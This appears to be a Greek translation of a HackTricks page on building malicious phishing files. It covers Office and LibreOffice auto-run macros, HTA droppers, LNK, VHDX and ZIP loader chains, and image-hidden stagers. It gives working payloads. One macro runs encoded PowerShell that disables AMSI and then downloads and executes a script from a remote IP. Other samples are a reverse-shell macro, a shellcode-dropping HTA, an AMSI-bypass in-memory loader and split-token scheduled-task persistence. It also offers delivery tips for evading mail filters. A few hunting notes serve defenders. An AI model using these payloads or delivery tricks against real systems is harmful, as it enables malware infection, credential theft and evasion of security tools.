# <span class="translation-source-anchor" id="phishing-files--documents"></span>Αρχεία και έγγραφα ηλεκτρονικού ψαρέματος

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="office-documents"></span>Έγγραφα του Office

Το Microsoft Word επικυρώνει τα δεδομένα του αρχείου πριν το ανοίξει. Η επικύρωση των δεδομένων πραγματοποιείται με τη μορφή αναγνώρισης της δομής των δεδομένων, σύμφωνα με το πρότυπο OfficeOpenXML. Αν παρουσιαστεί κάποιο σφάλμα κατά την αναγνώριση της δομής των δεδομένων, το αρχείο που αναλύεται δεν θα ανοίξει.

Συνήθως, τα αρχεία Word που περιέχουν μακροεντολές χρησιμοποιούν την επέκταση `.docm`. Ωστόσο, είναι δυνατό να μετονομαστεί το αρχείο αλλάζοντας την επέκτασή του, διατηρώντας παράλληλα τη δυνατότητα εκτέλεσης των μακροεντολών του.\
Για παράδειγμα, τα αρχεία RTF δεν υποστηρίζουν μακροεντολές από σχεδιασμό, αλλά ένα αρχείο DOCM που μετονομάζεται σε RTF θα αντιμετωπιστεί από το Microsoft Word και θα μπορεί να εκτελεί μακροεντολές.\
Οι ίδιες εσωτερικές λειτουργίες και μηχανισμοί ισχύουν για όλα τα προγράμματα της σουίτας Microsoft Office (Excel, PowerPoint κ.λπ.).

Μπορείτε να χρησιμοποιήσετε την ακόλουθη εντολή για να ελέγξετε ποιες επεκτάσεις θα εκτελεστούν από ορισμένα προγράμματα του Office:

```bash
assoc | findstr /i "word excel powerp"
```

Τα αρχεία DOCX που αναφέρονται σε ένα απομακρυσμένο πρότυπο (Αρχείο – Επιλογές – Πρόσθετα – Διαχείριση: Πρότυπα – Μετάβαση), το οποίο περιλαμβάνει μακροεντολές, μπορούν επίσης να «εκτελέσουν» μακροεντολές.

### <span class="translation-source-anchor" id="external-image-load"></span>Φόρτωση εξωτερικής εικόνας

Μεταβείτε στη διεύθυνση: _Εισαγωγή --> Γρήγορα τμήματα --> Πεδίο_\
_**Κατηγορίες**: Συνδέσεις και αναφορές, **Ονόματα πεδίων**: includePicture, και **Όνομα αρχείου ή URL**:_ http://<ip>/whatever

![Έγγραφα του Office - Φόρτωση εξωτερικής εικόνας: Μεταβείτε στη διεύθυνση: Εισαγωγή -- Γρήγορα τμήματα -- Πεδίο](<../../images/image (155).png>)

Για την ανάλυση ενός εγγράφου που λάβατε αντί για τη δημιουργία ενός, δείτε την [Ανάλυση μακροεντολών VBA: άχρηστος κώδικας και UserForms](../basic-forensic-methodology/specific-software-file-type-tricks/office-file-analysis.md#vba-macro-analysis-junk-code-and-userforms).

### <span class="translation-source-anchor" id="macros-backdoor"></span>Κερκόπορτα μέσω μακροεντολών

Οι μακροεντολές μπορούν να χρησιμοποιηθούν για την εκτέλεση αυθαίρετου κώδικα από το έγγραφο.

#### <span class="translation-source-anchor" id="autoload-functions"></span>Λειτουργίες αυτόματης φόρτωσης

Όσο πιο συνηθισμένες είναι, τόσο πιθανότερο είναι να τις εντοπίσει το λογισμικό προστασίας από ιούς.

- AutoOpen()
- Document_Open()

#### <span class="translation-source-anchor" id="macros-code-examples"></span>Παραδείγματα κώδικα μακροεντολών

```vba
Sub AutoOpen()
    CreateObject("WScript.Shell").Exec ("powershell.exe -nop -Windowstyle hidden -ep bypass -enc JABhACAAPQAgACcAUwB5AHMAdABlAG0ALgBNAGEAbgBhAGcAZQBtAGUAbgB0AC4AQQB1AHQAbwBtAGEAdABpAG8AbgAuAEEAJwA7ACQAYgAgAD0AIAAnAG0AcwAnADsAJAB1ACAAPQAgACcAVQB0AGkAbABzACcACgAkAGEAcwBzAGUAbQBiAGwAeQAgAD0AIABbAFIAZQBmAF0ALgBBAHMAcwBlAG0AYgBsAHkALgBHAGUAdABUAHkAcABlACgAKAAnAHsAMAB9AHsAMQB9AGkAewAyAH0AJwAgAC0AZgAgACQAYQAsACQAYgAsACQAdQApACkAOwAKACQAZgBpAGUAbABkACAAPQAgACQAYQBzAHMAZQBtAGIAbAB5AC4ARwBlAHQARgBpAGUAbABkACgAKAAnAGEAewAwAH0AaQBJAG4AaQB0AEYAYQBpAGwAZQBkACcAIAAtAGYAIAAkAGIAKQAsACcATgBvAG4AUAB1AGIAbABpAGMALABTAHQAYQB0AGkAYwAnACkAOwAKACQAZgBpAGUAbABkAC4AUwBlAHQAVgBhAGwAdQBlACgAJABuAHUAbABsACwAJAB0AHIAdQBlACkAOwAKAEkARQBYACgATgBlAHcALQBPAGIAagBlAGMAdAAgAE4AZQB0AC4AVwBlAGIAQwBsAGkAZQBuAHQAKQAuAGQAbwB3AG4AbABvAGEAZABTAHQAcgBpAG4AZwAoACcAaAB0AHQAcAA6AC8ALwAxADkAMgAuADEANgA4AC4AMQAwAC4AMQAxAC8AaQBwAHMALgBwAHMAMQAnACkACgA=")
End Sub
```

```vba
Sub AutoOpen()

  Dim Shell As Object
  Set Shell = CreateObject("wscript.shell")
  Shell.Run "calc"

End Sub
```

```vba
Dim author As String
author = oWB.BuiltinDocumentProperties("Author")
With objWshell1.Exec("powershell.exe -nop -Windowsstyle hidden -Command-")
 .StdIn.WriteLine author
 .StdIn.WriteBlackLines 1
```

```vba
Dim proc As Object
Set proc = GetObject("winmgmts:\\.\root\cimv2:Win32_Process")
proc.Create "powershell <beacon line generated>
```

#### <span class="translation-source-anchor" id="excel-workbook_open-with-payload-fragments-in-cells"></span>Excel `Workbook_Open` με τμήματα ωφέλιμου φορτίου σε κελιά

Μια μακροεντολή `.xlsm` μπορεί να αποθηκεύει ένα κωδικοποιημένο εκτελέσιμο αρχείο σε κελιά του φύλλου εργασίας αντί στον πηγαίο κώδικα VBA. Στο παράδειγμα που αναφέρθηκε, η `Workbook_Open` καλεί μια ρουτίνα που συνενώνει δεδομένα Base64 από το `Sheets("Sheet 1").Range("D11")` και τα επόμενα κελιά μέχρι να συναντήσει ένα κενό κελί, τα αποκωδικοποιεί, τα γράφει στη θέση `%ProgramData%` και τα εκκινεί. Η μακροεντολή πρέπει να είναι ενεργοποιημένη ή να επιτρέπεται να εκτελείται αυτόματα· το απόσπασμα δείχνει μόνο την ανασύνθεση των δεδομένων από τα κελιά, όχι τις βοηθητικές συναρτήσεις αποκωδικοποίησης και εγγραφής αρχείων.<sup>[[17]](#references)[[18]](#references)</sup>

```vba
Set payload_range = Sheets("Sheet 1").Range("D11")
Do While payload_range.Value <> ""
    base64_payload = base64_payload & payload_range.Value
    Set payload_range = payload_range.Offset(1, 0)
Loop
```

Η αναφερόμενη ρουτίνα γράφει το αρχείο και το εκκινεί μόνο όταν `Dir(payload) = ""`. Αν αυτή η διαδρομή υπάρχει ήδη, παραλείπει και τις δύο ενέργειες στα επόμενα ανοίγματα.<sup>[[17]](#references)</sup>

#### <span class="translation-source-anchor" id="manually-remove-metadata"></span>Μη αυτόματη κατάργηση μεταδεδομένων

Μεταβείτε στο **Αρχείο > Πληροφορίες > Επιθεώρηση εγγράφου > Επιθεώρηση εγγράφου**, για να ανοίξει ο Επιθεωρητής εγγράφων. Κάντε κλικ στην επιλογή **Επιθεώρηση** και, στη συνέχεια, στην επιλογή **Κατάργηση όλων** δίπλα στην επιλογή **Ιδιότητες εγγράφου και προσωπικές πληροφορίες**.

#### <span class="translation-source-anchor" id="doc-extension"></span>Επέκταση DOC

Όταν ολοκληρώσετε, επιλέξτε το αναπτυσσόμενο μενού **Αποθήκευση ως τύπος** και αλλάξτε τη μορφή από **`.docx`** σε **Word 97-2003 `.doc`**.\
Κάντε το επειδή **δεν μπορείτε να αποθηκεύσετε μακροεντολές μέσα σε ένα `.docx`** και υπάρχει **στίγμα** **γύρω από** την επέκταση με δυνατότητα μακροεντολών **`.docm`** (π.χ. το εικονίδιο μικρογραφίας έχει ένα τεράστιο `!` και ορισμένες πύλες ιστού/ηλεκτρονικού ταχυδρομείου τις αποκλείουν εντελώς). Επομένως, αυτή η **παλαιού τύπου επέκταση `.doc` είναι ο καλύτερος συμβιβασμός**.

#### <span class="translation-source-anchor" id="malicious-macros-generators"></span>Δημιουργοί κακόβουλων μακροεντολών

- macOS
  - [**macphish**](https://github.com/cldrn/macphish)
  - [**Δημιουργός μακροεντολών Mythic**](https://github.com/cedowens/Mythic-Macro-Generator)

## <span class="translation-source-anchor" id="libreoffice-odt-auto-run-macros-basic"></span>Μακροεντολές αυτόματης εκτέλεσης του LibreOffice ODT (Basic)

Τα έγγραφα LibreOffice Writer μπορούν να ενσωματώνουν μακροεντολές Basic και να τις εκτελούν αυτόματα όταν ανοίγεται το αρχείο, συνδέοντας τη μακροεντολή με το συμβάν **Άνοιγμα εγγράφου** (Εργαλεία → Προσαρμογή → Συμβάντα → Άνοιγμα εγγράφου → Μακροεντολή…).<sup>[[1]](#references)</sup> Μια απλή μακροεντολή αντίστροφου κελύφους μοιάζει ως εξής:

```vb
Sub Shell
    Shell("cmd /c powershell -enc BASE64_PAYLOAD"""")
End Sub
```

Προσέξτε τα διπλά εισαγωγικά (`""`) μέσα στη συμβολοσειρά – το LibreOffice Basic τα χρησιμοποιεί για να διαφύγει τα κυριολεκτικά εισαγωγικά, επομένως τα payload που τελειώνουν με `...==""")` διατηρούν ισορροπημένα τόσο την εσωτερική εντολή όσο και το όρισμα Shell.

Συμβουλές παράδοσης:

- Αποθηκεύστε ως `.odt` και συνδέστε τη μακροεντολή με το συμβάν του εγγράφου, ώστε να εκτελείται αμέσως μόλις αυτό ανοιχτεί.
- Όταν στέλνετε email με το `swaks`, χρησιμοποιήστε το `--attach @resume.odt` (το `@` είναι απαραίτητο, ώστε να σταλούν τα bytes του αρχείου και όχι η συμβολοσειρά του ονόματός του ως συνημμένο). Αυτό είναι κρίσιμο όταν γίνεται κατάχρηση διακομιστών SMTP που δέχονται αυθαίρετους παραλήπτες `RCPT TO` χωρίς επικύρωση.

## <span class="translation-source-anchor" id="hta-files"></span>Αρχεία HTA

Ένα HTA είναι ένα πρόγραμμα Windows που **συνδυάζει HTML και γλώσσες σεναρίων (όπως VBScript και JScript)**. Δημιουργεί τη διεπαφή χρήστη και εκτελείται ως εφαρμογή «πλήρως έμπιστη», χωρίς τους περιορισμούς του μοντέλου ασφαλείας ενός προγράμματος περιήγησης.

Ένα HTA εκτελείται με το **`mshta.exe`**, το οποίο συνήθως **εγκαθίσταται** μαζί με τον **Internet Explorer**, καθιστώντας το **`mshta` εξαρτημένο από τον IE**. Επομένως, αν έχει απεγκατασταθεί, τα HTA δεν θα μπορούν να εκτελεστούν.

```html
<--! Basic HTA Execution -->
<html>
  <head>
    <title>Hello World</title>
  </head>
  <body>
    <h2>Hello World</h2>
    <p>This is an HTA...</p>
  </body>

  <script language="VBScript">
    Function Pwn()
      Set shell = CreateObject("wscript.Shell")
      shell.run "calc"
    End Function

    Pwn
  </script>
</html>
```

```html
<--! Cobal Strike generated HTA without shellcode -->
<script language="VBScript">
  Function var_func()
  	var_shellcode = "<shellcode>"

  	Dim var_obj
  	Set var_obj = CreateObject("Scripting.FileSystemObject")
  	Dim var_stream
  	Dim var_tempdir
  	Dim var_tempexe
  	Dim var_basedir
  	Set var_tempdir = var_obj.GetSpecialFolder(2)
  	var_basedir = var_tempdir & "\" & var_obj.GetTempName()
  	var_obj.CreateFolder(var_basedir)
  	var_tempexe = var_basedir & "\" & "evil.exe"
  	Set var_stream = var_obj.CreateTextFile(var_tempexe, true , false)
  	For i = 1 to Len(var_shellcode) Step 2
  	    var_stream.Write Chr(CLng("&H" & Mid(var_shellcode,i,2)))
  	Next
  	var_stream.Close
  	Dim var_shell
  	Set var_shell = CreateObject("Wscript.Shell")
  	var_shell.run var_tempexe, 0, true
  	var_obj.DeleteFile(var_tempexe)
  	var_obj.DeleteFolder(var_basedir)
  End Function

  var_func
  self.close
</script>
```

## <span class="translation-source-anchor" id="fake-attachment-cards-in-html-email"></span>Ψεύτικες κάρτες συνημμένων σε μηνύματα HTML

Ένα μήνυμα ηλεκτρονικού ταχυδρομείου HTML μπορεί να μιμηθεί την εγγενή κάρτα προεπισκόπησης συνημμένων ενός παρόχου, αντί να περιλαμβάνει πραγματικό συνημμένο. Η Talos παρατήρησε μια κάρτα Gmail ανακατασκευασμένη από τέσσερα ενσωματωμένα τμήματα MIME PNG κωδικοποιημένα σε Base64. Ολόκληρο το οπτικό στοιχείο ήταν περικλεισμένο σε έναν σύνδεσμο, ενώ μια τιμή παραλήπτη στο `?m=<target-id>` επέτρεπε την παρακολούθηση ανά παραλήπτη. Ο σύνδεσμος άρχιζε με `//` αντί για `http://` ή `https://`· τα προγράμματα περιήγησης επιλύουν αυτή τη μορφή σχετικής διαδρομής ως προς το πρωτόκολλο, αλλά τα εργαλεία εξαγωγής URL που εντοπίζουν μόνο πλήρως προσδιορισμένα URL μπορεί να μην την αναγνωρίσουν.<sup>[[11]](#references)</sup>

Κατά την ανάλυση, εξετάστε το ακατέργαστο MIME αντί να εμπιστεύεστε τη λίστα συνημμένων όπως εμφανίζεται. Ανακατασκευάστε πώς τα ενσωματωμένα τμήματα εικόνας σχηματίζουν την οπτική κάρτα, εντοπίστε τον σύνδεσμο που την περικλείει και κανονικοποιήστε τις τιμές `href` σχετικές με το πρωτόκολλο πριν εξαγάγετε URL.<sup>[[11]](#references)</sup>

Για δοκιμές πλαστογράφησης αποστολέα φακέλου/κεφαλίδας και ευθυγράμμισης DMARC, δείτε τα [αντίμετρα για την πλαστογράφηση αλληλογραφίας SMTP](../../network-services-pentesting/pentesting-smtp/index.html#spf-pass-with-an-unaligned-visible-sender).

## <span class="translation-source-anchor" id="forcing-ntlm-authentication"></span>Εξαναγκασμός ελέγχου ταυτότητας NTLM

Υπάρχουν διάφοροι τρόποι να **εξαναγκάσετε «απομακρυσμένα» τον έλεγχο ταυτότητας NTLM**· για παράδειγμα, θα μπορούσατε να προσθέσετε **αόρατες εικόνες** σε email ή σε HTML στα οποία θα αποκτήσει πρόσβαση ο χρήστης (ακόμη και μέσω HTTP MitM;). Ή να στείλετε στο θύμα τη **διεύθυνση αρχείων** που θα **ενεργοποιήσουν** έναν **έλεγχο ταυτότητας** απλώς και μόνο με το **άνοιγμα του φακέλου.**

**Δείτε αυτές και άλλες ιδέες στις ακόλουθες σελίδες:**


{{#ref}}
../../windows-hardening/active-directory-methodology/printers-spooler-service-abuse.md
{{#endref}}


{{#ref}}
../../windows-hardening/ntlm/places-to-steal-ntlm-creds.md
{{#endref}}

### <span class="translation-source-anchor" id="ntlm-relay"></span>Αναμετάδοση NTLM

Μην ξεχνάτε ότι μπορείτε όχι μόνο να κλέψετε το hash ή τα διαπιστευτήρια ελέγχου ταυτότητας, αλλά και να **εκτελέσετε επιθέσεις αναμετάδοσης NTLM**:

- [**Επιθέσεις αναμετάδοσης NTLM**](../pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks.md#ntlm-relay-attack)
- [**AD CS ESC8 (αναμετάδοση NTLM σε πιστοποιητικά)**](../../windows-hardening/active-directory-methodology/ad-certificates/domain-escalation.md#ntlm-relay-to-ad-cs-http-endpoints--esc8)

## <span class="translation-source-anchor" id="lnk-to-ftpexe-local-command-staging"></span>Στάδιο τοπικών εντολών μέσω LNK προς `ftp.exe`

Μια συντόμευση μπορεί να εκκινήσει το `ftp.exe -s:icon.ico` με ένα αρχείο εντολών κειμένου που μεταμφιέζεται μέσω επέκτασης εικόνας.<sup>[[12]](#references)</sup> Η επιλογή `-s:` διαβάζει τοπικές εντολές FTP· στα Windows 8 και νεότερες εκδόσεις, το αρχείο πρέπει να είναι κωδικοποιημένο σε UTF-8.<sup>[[13]](#references)</sup> Μια γραμμή που αρχίζει με `!` εκτελεί μια τοπική εντολή μέσω του `cmd /c`, χωρίς να στέλνει αυτή την εντολή σε διακομιστή FTP. Δεν απαιτείται σύνδεση FTP για αυτήν την τοπική διαδρομή εκτέλεσης.<sup>[[14]](#references)</sup> Στην αναφερόμενη αλυσίδα, το σενάριο FTP παρέπεμπε σε ένα δεύτερο αρχείο εντολών. Σημασία έχει ολόκληρη η γραμμή `!`: η εντολή `!more res.ico` από μόνη της εμφανίζει το αρχείο, ενώ η διοχέτευση σε `cmd` εκτελεί τα περιεχόμενά του.<sup>[[12]](#references)[[14]](#references)</sup>

Η ίδια αλυσίδα χρησιμοποιούσε μια επαναλαμβανόμενη εργασία για να ξαναδιαβάζει ένα εγγράψιμο αρχείο εντολών, αντί να εγκαθιστά νέο εκτελέσιμο σε κάθε ενημέρωση. Η ενέργεια της εργασίας ήταν `conhost --headless cmd /c more C:\Users\Public\Music\err.log|cmd`· το αρχείο περιείχε μια εντολή που ανακτούσε οδηγίες κατά την εκτέλεσή της. Μια σχετική παραλλαγή κατέβαζε ένα αντικαταστατικό αρχείο εντολών πριν από την προγραμματισμένη εκτέλεση. Το αρχείο πρέπει να υπάρχει και να είναι αναγνώσιμο όταν ενεργοποιείται η εργασία· το `conhost` δεν αναβαθμίζει τα δικαιώματα της εργασίας πέρα από το διαμορφωμένο διακριτικό χρήστη.<sup>[[12]](#references)</sup> Δείτε την [εκτέλεση προγραμματισμένων εργασιών](../../windows-hardening/lateral-movement/atexec.md) για λεπτομέρειες σχετικά με τις εργασίες.

## <span class="translation-source-anchor" id="vhdx-shortcut-with-hidden-msi-and-decoy-document"></span>Συντόμευση VHDX με κρυφό MSI και παραπλανητικό έγγραφο

Ένα προσαρτημένο VHDX μπορεί να εμφανίζει ένα ορατό LNK, ενώ στον ίδιο τόμο διατηρεί κρυφά ένα MSI και ένα παραπλανητικό υπολογιστικό φύλλο. Στην αναφερόμενη αλυσίδα, το LNK χρησιμοποιούσε το `cmd.exe /c Visa_Details.msi & Attachment-2.xls`. Ο διαχωριστής `&` ανοίγει το παραπλανητικό αρχείο ακόμη κι αν αποτύχει η εντολή του προγράμματος εγκατάστασης· το άνοιγμα του εγγράφου δεν αποδεικνύει ότι η εγκατάσταση ολοκληρώθηκε επιτυχώς. Αυτή είναι μια παραλλαγή παράδοσης της [εκτέλεσης προσαρμοσμένων ενεργειών MSI](../../windows-hardening/windows-local-privilege-escalation/create-msi-with-wix.md), όχι από μόνη της κλιμάκωση δικαιωμάτων μέσω MSI.<sup>[[12]](#references)</sup>

Για αυτό το MSI, η τιμή `CustomAction.Type` **194** συνδυάζει ένα EXE αποθηκευμένο στον πίνακα `Binary` (**2**) με τις σημαίες αγνόησης κωδικού επιστροφής (**64**) και ασύγχρονης εκτέλεσης (**128**). Ο συνδυασμός **64 + 128** σημαίνει ότι το Windows Installer δεν περιμένει να ολοκληρωθεί το EXE· η σημαία 128 από μόνη της θα περίμενε μέχρι το τέλος της ακολουθίας.<sup>[[15]](#references)[[16]](#references)</sup> Πριν αποδώσετε την εκτέλεση σε αυτό το ενσωματωμένο EXE, ελέγξτε το `Source` της ενέργειας σε σχέση με τον πίνακα `Binary` και τη θέση της στο `InstallExecuteSequence`, πριν αποδώσετε την εκτέλεση σε αυτό το ενσωματωμένο EXE.<sup>[[12]](#references)[[15]](#references)</sup> Μια [διαδρομή UNC WebDAV μπορεί να παραδώσει ένα απομακρυσμένο MSI](../../network-services-pentesting/pentesting-web/put-method-webdav.md#remote-msi-from-a-webdav-unc-path), αλλά πρόκειται για διαφορετικό σημείο εισόδου.

## <span class="translation-source-anchor" id="lnk-loaders--zip-embedded-payloads-fileless-chain"></span>Φορτωτές LNK + ενσωματωμένα σε ZIP ωφέλιμα φορτία (αλυσίδα χωρίς αρχεία)

Ιδιαίτερα αποτελεσματικές καμπάνιες παραδίδουν ένα ZIP που περιέχει δύο νόμιμα έγγραφα-παραπλανητικά (PDF/DOCX) και ένα κακόβουλο .lnk. Το τέχνασμα είναι ότι ο πραγματικός φορτωτής PowerShell είναι αποθηκευμένος στα ακατέργαστα byte του ZIP μετά από έναν μοναδικό δείκτη, και το .lnk τον αποσπά και τον εκτελεί εξ ολοκλήρου στη μνήμη.<sup>[[2]](#references)</sup>

Τυπική ροή που υλοποιείται από τη μονογραμμική εντολή PowerShell του .lnk:

1) Εντοπισμός του αρχικού ZIP σε συνήθεις διαδρομές: Επιφάνεια εργασίας, Λήψεις, Έγγραφα, %TEMP%, %ProgramData% και ο γονικός φάκελος του τρέχοντος καταλόγου εργασίας.
2) Ανάγνωση των byte του ZIP και εύρεση ενός σκληρά κωδικοποιημένου δείκτη (π.χ. xFIQCV). Ό,τι ακολουθεί μετά τον δείκτη είναι το ενσωματωμένο ωφέλιμο φορτίο PowerShell.
3) Αντιγραφή του ZIP στο %ProgramData%, εξαγωγή εκεί και άνοιγμα του παραπλανητικού .docx ώστε να φαίνεται νόμιμο.
4) Παράκαμψη του AMSI για την τρέχουσα διεργασία: `[System.Management.Automation.AmsiUtils]::amsiInitFailed = $true`
5) Αποσυσκότιση του επόμενου σταδίου (π.χ. αφαίρεση όλων των χαρακτήρων #) και εκτέλεσή του στη μνήμη.

Παράδειγμα βασικού σκελετού PowerShell για την απόσπαση και εκτέλεση του ενσωματωμένου σταδίου:

```powershell
$marker   = [Text.Encoding]::ASCII.GetBytes('xFIQCV')
$paths    = @(
  "$env:USERPROFILE\Desktop", "$env:USERPROFILE\Downloads", "$env:USERPROFILE\Documents",
  "$env:TEMP", "$env:ProgramData", (Get-Location).Path, (Get-Item '..').FullName
)
$zip = Get-ChildItem -Path $paths -Filter *.zip -ErrorAction SilentlyContinue -Recurse | Sort-Object LastWriteTime -Descending | Select-Object -First 1
if(-not $zip){ return }
$bytes = [IO.File]::ReadAllBytes($zip.FullName)
$idx   = [System.MemoryExtensions]::IndexOf($bytes, $marker)
if($idx -lt 0){ return }
$stage = $bytes[($idx + $marker.Length) .. ($bytes.Length-1)]
$code  = [Text.Encoding]::UTF8.GetString($stage) -replace '#',''
[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils').GetField('amsiInitFailed','NonPublic,Static').SetValue($null,$true)
Invoke-Expression $code
```

Σημειώσεις
- Η παράδοση συχνά εκμεταλλεύεται υποτομείς αξιόπιστων PaaS (π.χ. *.herokuapp.com) και ενδέχεται να ελέγχει την πρόσβαση στα ωφέλιμα φορτία (να παρέχει ακίνδυνα ZIP ανάλογα με την IP/UA).
- Το επόμενο στάδιο συχνά αποκρυπτογραφεί shellcode σε base64/XOR και το εκτελεί μέσω Reflection.Emit + VirtualAlloc, ώστε να ελαχιστοποιήσει τα ίχνη στον δίσκο.

Μηχανισμός διατήρησης παρουσίας που χρησιμοποιείται στην ίδια αλυσίδα
- Παραβίαση COM TypeLib του στοιχείου ελέγχου Microsoft Web Browser, ώστε IE/Explorer ή οποιαδήποτε εφαρμογή το ενσωματώνει να επανεκκινεί αυτόματα το ωφέλιμο φορτίο.<sup>[[2]](#references)[[4]](#references)</sup> Δείτε λεπτομέρειες και έτοιμες προς χρήση εντολές εδώ:

{{#ref}}
../../windows-hardening/windows-local-privilege-escalation/com-hijacking.md
{{#endref}}

Hunting/IOCs
- Αρχεία ZIP που περιέχουν τη συμβολοσειρά δείκτη ASCII (π.χ. xFIQCV) προσαρτημένη στα δεδομένα του αρχείου.
- .lnk που απαριθμεί τους γονικούς φακέλους/φακέλους χρήστη για να εντοπίσει το ZIP και ανοίγει ένα παραπλανητικό έγγραφο.
- Παραποίηση του AMSI μέσω του `[System.Management.Automation.AmsiUtils]::amsiInitFailed`.
- Μακροχρόνιες επιχειρηματικές συνομιλίες που καταλήγουν σε συνδέσμους φιλοξενούμενους σε αξιόπιστους τομείς PaaS.

## <span class="translation-source-anchor" id="lnk-decoy-first-staging--scheduled-task-persistence--trusted-cpl-side-loading"></span>Σταδιοποίηση LNK με πρώτα το παραπλανητικό αρχείο → διατήρηση παρουσίας μέσω προγραμματισμένης εργασίας → πλευρική φόρτωση αξιόπιστου CPL

Ένα ακόμη επαναλαμβανόμενο μοτίβο είναι ένα **.lnk που παριστάνει έγγραφο`.lnk`** και ανοίγει αμέσως ένα ακίνδυνο δόλωμα, ενώ στο παρασκήνιο προετοιμάζει την πραγματική αλυσίδα.<sup>[[3]](#references)</sup>

Παρατηρημένη ροή εργασιών:
1. Η συντόμευση **μεταμφιέζεται σε PDF** και χρησιμοποιεί το `conhost.exe` ή έναν παρόμοιο διακομιστή μεσολάβησης για να εκκινήσει ένα συσκοτισμένο πρόγραμμα λήψης PowerShell.
2. Το PowerShell κατακερματίζει τα προφανή διακριτικά (`iw''r`, `g''c''i`, `r''e''n`, `c''p''i`, `&(g''cm sch*)`), ώστε οι απλοϊκές ανιχνεύσεις που αναζητούν τα `iwr`, `gci`, `ren`, `cpi` ή `schtasks` να μην εντοπίζουν την εντολή.
3. Το πρόγραμμα σταδιοποίησης κατεβάζει **πρώτα το παραπλανητικό έγγραφο**, το ανοίγει για το θύμα και έπειτα ανασυνθέτει τα κακόβουλα αρχεία στο παρασκήνιο.
4. Τα payloads μπορεί να αποθηκεύονται με **παραπλανητικές επεκτάσεις** και στη συνέχεια να μετονομάζονται με την αφαίρεση χαρακτήρων πλήρωσης, καθυστερώντας την εμφάνιση προφανών τεχνουργημάτων `.exe` / `.cpl`.
5. Η διατήρηση της πρόσβασης επιτυγχάνεται με μια **προγραμματισμένη εργασία που εκτελείται ανά λεπτό** , η οποία εκκινεί ένα έμπιστο δυαδικό αρχείο host από μια διαδρομή εγγράψιμη από τον χρήστη.

Ελάχιστες ενδείξεις για τον εντοπισμό αυτού του μοτίβου:

```powershell
# Suspicious split-token PowerShell seen in LNK chains
iw''r
r''e''n
&(g''cm sch*) /create /Sc minute /tn GoogleErrorReport /tr "$env:PUBLIC\Fondue"
```

Μια χρήσιμη διάταξη σταδιοποίησης που αξίζει να αναγνωρίζετε είναι:
- `C:\Users\Public\<decoy>.pdf`
- `C:\Users\Public\<trusted>.exe`
- `C:\Users\Public\<malicious>.cpl` ή `.dll`
- `C:\Windows\Tasks\<blob>.dat`

### <span class="translation-source-anchor" id="why-the-second-stage-is-stealthy"></span>Γιατί το δεύτερο στάδιο είναι δυσδιάκριτο

Στη μελέτη περίπτωσης της Rapid7, η προγραμματισμένη εργασία εκκινούσε επανειλημμένα το **`Fondue.exe`** από το `C:\Users\Public\`. Επειδή το **`APPWIZ.cpl`** είχε τοποθετηθεί δίπλα του και εξήγαγε το **`RunFODW`**, το έμπιστο δυαδικό αρχείο της Microsoft φόρτωνε μέσω πλευρικής φόρτωσης το CPL του εισβολέα αντί για το νόμιμο αντίγραφο του συστήματος.

Στη συνέχεια, το CPL:
- Διαβάζει ένα blob **AES-256-CBC** από το `C:\Windows\Tasks\editor.dat`
- Το αποκρυπτογραφεί μέσω του **Windows CNG / `bcrypt.dll`**
- Δεσμεύει εκτελέσιμη μνήμη και αντιγράφει το αποκρυπτογραφημένο shellcode
- Το εκτελεί έμμεσα, περνώντας τον δείκτη του shellcode ως callback στη **`EnumUILanguagesW`**

Αυτό το τελευταίο βήμα αξίζει να διερευνηθεί ξεχωριστά: το κακόβουλο λογισμικό συχνά αποφεύγει ένα άμεσο άλμα `((void(*)())buf)()` και αντ' αυτού καταχράται ένα **νόμιμο WinAPI που δέχεται callback** για να μεταφέρει την εκτέλεση.

Το αποκρυπτογραφημένο payload σε αυτήν την καμπάνια ήταν shellcode **Donut** , το οποίο στη συνέχεια χαρτογράφησε πλήρως το τελικό PE στη μνήμη και τροποποίησε τα **AMSI/WLDP/ETW** στην τρέχουσα διεργασία πριν παραδώσει την εκτέλεση. Για περισσότερες πληροφορίες σχετικά με την πλευρική φόρτωση και τη μετεπεξεργασία με παραμονή στη μνήμη, δείτε:

{{#ref}}
../../windows-hardening/windows-local-privilege-escalation/dll-hijacking/README.md
{{#endref}}

{{#ref}}
../../windows-hardening/av-bypass.md
{{#endref}}

Πρακτικά σημεία αναζήτησης:
- Ένα `.lnk` εκκινεί το `powershell.exe` ή το `conhost.exe` και ακολουθεί ένα εμφανές παραπλανητικό έγγραφο.
- Λήψεις μικρής διάρκειας στο **`C:\Users\Public\`** και αμέσως μετά μετονομασίες από ακατανόητες επεκτάσεις.
- Προγραμματισμένες εργασίες με αδιάφορα ονόματα, όπως `GoogleErrorReport`, που εκτελούνται από **καταλόγους εγγράψιμους από τον χρήστη**.
- Έμπιστα δυαδικά αρχεία φορτώνουν αρχεία **`.cpl` / `.dll`** από τον ίδιο κατάλογο εκτός συστήματος.
- Blob κειμένου Base64 που εγγράφονται στο **`C:\Windows\Tasks\`** και στη συνέχεια διαβάζονται από τη μονάδα που φορτώθηκε μέσω πλευρικής φόρτωσης.

Για απευθείας απομακρυσμένη φόρτωση μικροεφαρμογών αντί για τοπική πλευρική φόρτωση CPL, ανατρέξτε στην ενότητα [Μικροεφαρμογές του Πίνακα Ελέγχου μέσω WebDAV](../../network-services-pentesting/pentesting-web/put-method-webdav.md#remote-control-panel-applets-over-webdav).

## <span class="translation-source-anchor" id="steganography-delimited-payloads-in-images-powershell-stager"></span>Payloads οριοθετημένα με στεγανογραφικούς δείκτες σε εικόνες (stager PowerShell)

Οι πρόσφατες αλυσίδες φόρτωσης παραδίδουν ένα συσκοτισμένο JavaScript/VBS που αποκωδικοποιεί και εκτελεί έναν stager PowerShell σε Base64. Αυτός ο stager κατεβάζει μια εικόνα (συχνά GIF) που περιέχει ένα DLL .NET κωδικοποιημένο σε Base64 και κρυμμένο ως απλό κείμενο ανάμεσα σε μοναδικούς δείκτες αρχής/τέλους. Το σενάριο αναζητά αυτούς τους οριοθέτες (παραδείγματα που έχουν εντοπιστεί στην πράξη: «<<sudo_png>> … <<sudo_odt>>>»), εξάγει το κείμενο ανάμεσά τους, αποκωδικοποιεί το Base64 σε byte, φορτώνει τη συναρμολόγηση στη μνήμη και καλεί μια γνωστή μέθοδο εισόδου με τη διεύθυνση URL του C2.<sup>[[5]](#references)</sup>

Ροή εργασίας
